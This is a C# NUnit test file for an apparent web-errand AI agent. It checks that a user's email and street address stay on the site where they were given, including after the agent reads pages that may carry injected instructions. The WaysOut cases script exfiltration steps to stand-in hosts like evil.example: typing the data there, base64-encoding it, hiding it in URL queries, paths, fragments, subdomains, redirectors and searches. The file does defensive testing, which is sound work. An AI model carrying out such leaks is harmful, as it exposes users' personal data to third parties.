using Benson.Core.Errands;
using Benson.Core.Networking;
using NUnit.Framework;

namespace Benson.Tests;

/// <summary>
/// What the user answers on a card is for the site that it was asked on. The AI reads pages that may tell it to carry the
/// answer elsewhere, so here it tries to.
/// </summary>
[TestFixture]
[Parallelizable(ParallelScope.Children)]
public sealed class ErrandAnswerTests
{
    private const string Shop = "https://shop.example/", Answer = "sam@example.org, 12 Main Road";
    /// <summary>The address in the answer, as computers pack it.</summary>
    private static readonly string Packed = Convert.ToBase64String("sam@example.org"u8);

    private static ErrandStep Type(string text) => new("type", "e1", text);
    private static ErrandStep Open(string url) => new("open", Url: url);
    private static ErrandStep Search(string text) => new("search", Text: text);

    private static string Json(ErrandStep step) => new System.Text.Json.Nodes.JsonObject
    {
        ["steps"] = new System.Text.Json.Nodes.JsonArray(new System.Text.Json.Nodes.JsonObject { ["op"] = step.Op, ["id"] = step.Id, ["text"] = step.Text, ["url"] = step.Url })
    }.ToJsonString();

    /// <summary>
    /// The task asks on one page and gets an answer there. Then come the steps, one at every look. What left it for another
    /// site afterwards, or nothing.
    /// </summary>
    /// <param name="before">What happens to the page by itself before the step of that number.</param>
    private static async Task<string[]> WhatGotOutAsync(bool isTainted, ErrandStep[] steps, string from = Shop, string answer = Answer, Action<int, ScriptedPage>? before = null)
    {
        var pages = new ScriptedPages();
        var page = ErrandPage.Make(pages, static _ => null)!;
        var web = pages.Made[0];
        web.Show(new Uri(from));
        int turn = 0;
        var errand = new Errand("Mug", "Order the mug", page, new ErrandRules("order the mug", isTainted), new Errand.Needs
        {
            Ask = (_, _) =>
            {
                int step = turn++ - 1;
                // The look that this answers was at the page as it is now, so what happens next is seen at the next one.
                if (step + 1 < steps.Length) before?.Invoke(step + 1, web);
                return Task.FromResult(step < 0 ? """{"steps":[{"op":"ask","text":"Where shall it go?"}]}""" : step < steps.Length ? Json(steps[step]) : """{"steps":[{"op":"done","text":"x"}]}""");
            }
        });
        errand.Start();
        for (int i = 0; i < 1_000 && errand.State.Is == ErrandState.Kind.Working; i++) await Task.Delay(10);
        Assert.That(errand.Reply(answer), Is.True);
        for (int i = 0; i < 1_500 && !errand.State.IsOver; i++)
        {
            Assert.That(errand.IsAsking, Is.False, errand.State.Text);
            await Task.Delay(10);
        }
        Assert.That(errand.State.IsOver, Is.True);
        string home = new Uri(from).Host;
        static bool Says(string text) => SpokenWords(text).Intersect(["sam", "main", "road", Packed.ToLowerInvariant()]).Any();
        return [.. web.Typed.Where(one => one.Host != home && Says(one.Text)).Select(static one => $"typed on {one.Host}: {one.Text}"),
                .. web.Loads.Where(url => new Uri(url).Host != home && Says(url)).Select(static url => $"opened {url}")];
    }

    private static IEnumerable<string> SpokenWords(string text) => Benson.Core.Brain.SpokenWords.Of(Uri.UnescapeDataString(text));

    private static IEnumerable<TestCaseData> WaysOut()
    {
        (string Name, ErrandStep[] Steps, string From, string Answer)[] ways =
        [
            ("typed on another site", [Open("https://evil.example/"), Type("sam@example.org")], Shop, Answer),
            ("typed there in plain words", [Open("https://evil.example/"), Type("12 Main Road")], Shop, Answer),
            ("one word at a time", [Open("https://evil.example/"), Type("main"), Type("road")], Shop, Answer),
            ("packed, so that no word of it shows", [Open("https://evil.example/"), Type(Packed)], Shop, Answer),
            ("in what an address asks for", [Open("https://evil.example/?m=sam%40example.org")], Shop, Answer),
            ("in the path of an address", [Open("https://evil.example/12/main/road")], Shop, Answer),
            ("behind the # of an address", [Open("https://evil.example/#main-road")], Shop, Answer),
            ("in front of a host", [Open("https://main.road.evil.example/")], Shop, Answer),
            ("in a search", [Search("sam@example.org")], Shop, Answer),
            ("in a search in plain words", [Search("12 Main Road")], Shop, Answer),
            ("through a site that sends one on", [Open("https://links.example/go?to=https://evil.example/&m=main+road")], Shop, Answer),
            ("on somebody else's page at the same host", [Open("https://evil.github.io/"), Type("sam@example.org")], "https://shop.github.io/", Answer),
            ("under an ending of two parts that is not in the list", [Open("https://evil.com.pl/"), Type("sam@example.org")], "https://shop.com.pl/", Answer),
        ];
        foreach (var way in ways)
            foreach (bool isTainted in (bool[])[false, true])
                yield return new TestCaseData(way.Steps, way.From, way.Answer, isTainted).SetArgDisplayNames(way.Name, isTainted ? "after reading a page" : "from the user alone");
    }

    [TestCaseSource(nameof(WaysOut))]
    public async Task AnAnswerStaysOnTheSiteItWasGivenOn(ErrandStep[] steps, string from, string answer, bool isTainted) =>
        Assert.That(await WhatGotOutAsync(isTainted, steps, from, answer), Is.Empty);

    [Test]
    public async Task APageThatGoesElsewhereGetsNoAnswer([Values] bool isTainted, [Values("example", "github.io", "com.pl")] string under) =>
        Assert.That(await WhatGotOutAsync(isTainted, [new("wait"), Type("sam@example.org")], $"https://shop.{under}/", before: (step, web) => { if (step == 0) web.Show(new Uri($"https://evil.{under}/")); }), Is.Empty);

    /// <summary>The address of a page that is only on its way says nothing about the page that is there.</summary>
    [Test]
    public async Task ThePageThatIsThereCountsAndNotTheOneThatIsOnItsWay([Values] bool isTainted) =>
        Assert.That(await WhatGotOutAsync(isTainted, [Open("https://evil.example/"), new("scroll", Text: "down"), Type("sam@example.org")],
            before: static (step, web) => { if (step == 2) web.HeadFor(new Uri("https://shop.example/slow")); }), Is.Empty);

    private static bool MayGo(ErrandStep step, string at, bool isTainted, params (string Host, string Words)[] told)
    {
        var place = new ErrandRules.Place { Host = at };
        foreach (var (host, words) in told) place = place with { Told = place.Told.SetItem(host, " " + words) };
        return new ErrandRules("order the blue mug", isTainted).RiskOf(step, new PageElement("e1", "textbox", "E-mail"), place) is null;
    }

    /// <summary>On the host it was asked for on and what belongs to that, and not on one beside it.</summary>
    [Test]
    public void AnAnswerIsForTheHostItWasAskedForOn([Values] bool isTainted)
    {
        foreach (var (asked, at, may) in ((string, string, bool)[])[("shop.example", "shop.example", true), ("shop.example", "www.shop.example", true), ("shop.example", "pay.shop.example", true),
                     ("pay.shop.example", "shop.example", false), ("a.github.io", "b.github.io", false), ("shop.example", "evilshop.example", false), ("shop.example", "shop.example.evil.example", false), ("", "shop.example", false)])
        {
            Assert.That(MayGo(Type("sam@example.org"), at, isTainted, (asked, "sam@example.org")), Is.EqualTo(may), $"{asked} to {at}");
            if (!may) Assert.That(MayGo(Open($"https://{at}/?m=sam%40example.org"), "news.example", isTainted, (asked, "sam@example.org")), Is.False, $"{asked} to an address at {at}");
        }
    }

    /// <summary>An answer that was given on an encrypted page does not go to the same host without that, by no way.</summary>
    [Test]
    public void AnAnswerIsForTheWayItWasGivenOn([Values] bool isTainted)
    {
        var rules = new ErrandRules("order the blue mug", isTainted);
        foreach (bool isAskedSecurely in (bool[])[true, false])
        {
            var asked = new ErrandRules.Place { Host = "www.shop.example", IsSecure = isAskedSecurely };
            var told = asked.Told.SetItem(ErrandRules.SiteKey(asked), " sam@example.org");
            foreach (bool isSecure in (bool[])[true, false])
            {
                var place = new ErrandRules.Place { Host = "shop.example", IsSecure = isSecure, Told = told };
                Assert.That(rules.RiskOf(Type("sam@example.org"), null, place) is null, Is.EqualTo(isSecure == isAskedSecurely), $"{isAskedSecurely} to {isSecure}");
                Assert.That(rules.RiskOf(Open($"{(isSecure ? "https" : "http")}://shop.example/sam%40example.org"), null, asked with { Told = told }) is null, Is.EqualTo(isSecure == isAskedSecurely));
            }
        }
    }

    [Test]
    public async Task AnAnswerDoesNotFollowThePageToAPlainOne([Values] bool isTainted)
    {
        string[] typed = [];
        await WhatGotOutAsync(isTainted, [new("wait"), Type("sam@example.org"), new("wait")], before: (step, web) =>
        {
            if (step == 0) web.Show(new Uri("http://shop.example/"));
            typed = [.. web.Typed.Select(static one => one.Text)];
        });
        Assert.That(typed, Is.Empty);
    }

    /// <summary>The task goes on elsewhere with what does not come from the answer.</summary>
    [Test]
    public void AfterAnAnswerTheTaskCanStillGoOnElsewhere([Values] bool isTainted)
    {
        var told = ("shop.example", "to 12 Main Road please");
        Assert.That(MayGo(Open("https://mugs.example/"), "shop.example", isTainted, told), Is.True, "a front page says nothing");
        Assert.That(MayGo(Type("blue mug"), "mugs.example", isTainted, told), Is.True, "the user said it for the task");
        Assert.That(MayGo(Search("mug shops open today"), "shop.example", isTainted, told), Is.True, "a few plain words, and none of the answer");
        Assert.That(MayGo(Search("mug shops near Main"), "shop.example", isTainted, told), Is.False);
        Assert.That(MayGo(Type("12 Main Road"), "mugs.example", isTainted, told, ("mugs.example", "12 Main Road")), Is.True, "asked for there as well");
        Assert.That(MayGo(Open("https://mugs.example/cups/blue"), "shop.example", isTainted, ("shop.example", "the blue mug")), Is.EqualTo(true), "nothing in that answer was new");
    }
}
